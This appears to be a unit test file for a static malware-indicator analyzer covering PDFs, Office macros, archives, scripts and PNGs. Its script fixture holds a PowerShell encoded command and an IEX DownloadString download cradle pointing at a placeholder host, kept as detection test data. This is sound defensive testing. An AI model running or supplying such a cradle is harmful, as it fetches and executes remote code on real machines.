"""Unit tests for safe non-PE static file analyzer."""
import io
import zipfile

from app.services.non_pe_analyzer import analyze_non_pe_static, identify_file_format


def test_identify_and_analyze_pdf_with_js_token():
    pdf_bytes = b"%PDF-1.4\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >> endobj\n"
    assert identify_file_format(pdf_bytes, "doc.txt") == "pdf"
    res = analyze_non_pe_static(pdf_bytes, "doc.txt")
    assert res["detected_format"] == "pdf"
    assert res["ml_supported"] is False
    assert res["executed"] is False
    assert "pdf_javascript" in res["indicators"]
    assert "pdf_open_action" in res["indicators"]


def test_identify_and_analyze_docx_with_vba_macro():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("word/document.xml", "<w:document/>")
        zf.writestr("word/vbaProject.bin", b"fake-macro-bytes")
    data = buf.getvalue()
    assert identify_file_format(data, "invoice.docx") == "docx"
    res = analyze_non_pe_static(data, "invoice.docx")
    assert res["has_vba_macro"] is True
    assert "office_vba_macro" in res["indicators"]


def test_analyze_zip_detects_nested_executable():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("dropper/payload.ps1", "Write-Host hello")
    data = buf.getvalue()
    res = analyze_non_pe_static(data, "bundle.zip")
    assert res["detected_format"] == "zip"
    assert "archive_contains_executable" in res["indicators"]
    assert "dropper/payload.ps1" in res["executable_members"]


def test_analyze_script_detects_suspicious_tokens():
    script = b"powershell -EncodedCommand ZQBjAGgAbwAgAGgAaQA=; IEX(New-Object Net.WebClient).DownloadString('http://x')"
    res = analyze_non_pe_static(script, "update.ps1")
    assert res["detected_format"] == "script"
    assert "powershell_encoded_cmd" in res["indicators"]
    assert "invoke_expression" in res["indicators"]
    assert "download_cradle" in res["indicators"]


def test_analyze_png_detects_trailing_payload():
    png = b"\x89PNG\r\n\x1a\n" + b"\x00" * 16 + b"IEND\xaeB`\x82" + b"X" * 128
    res = analyze_non_pe_static(png, "logo.png")
    assert res["detected_format"] == "png"
    assert res["trailing_bytes"] == 128
    assert "image_trailing_payload" in res["indicators"]
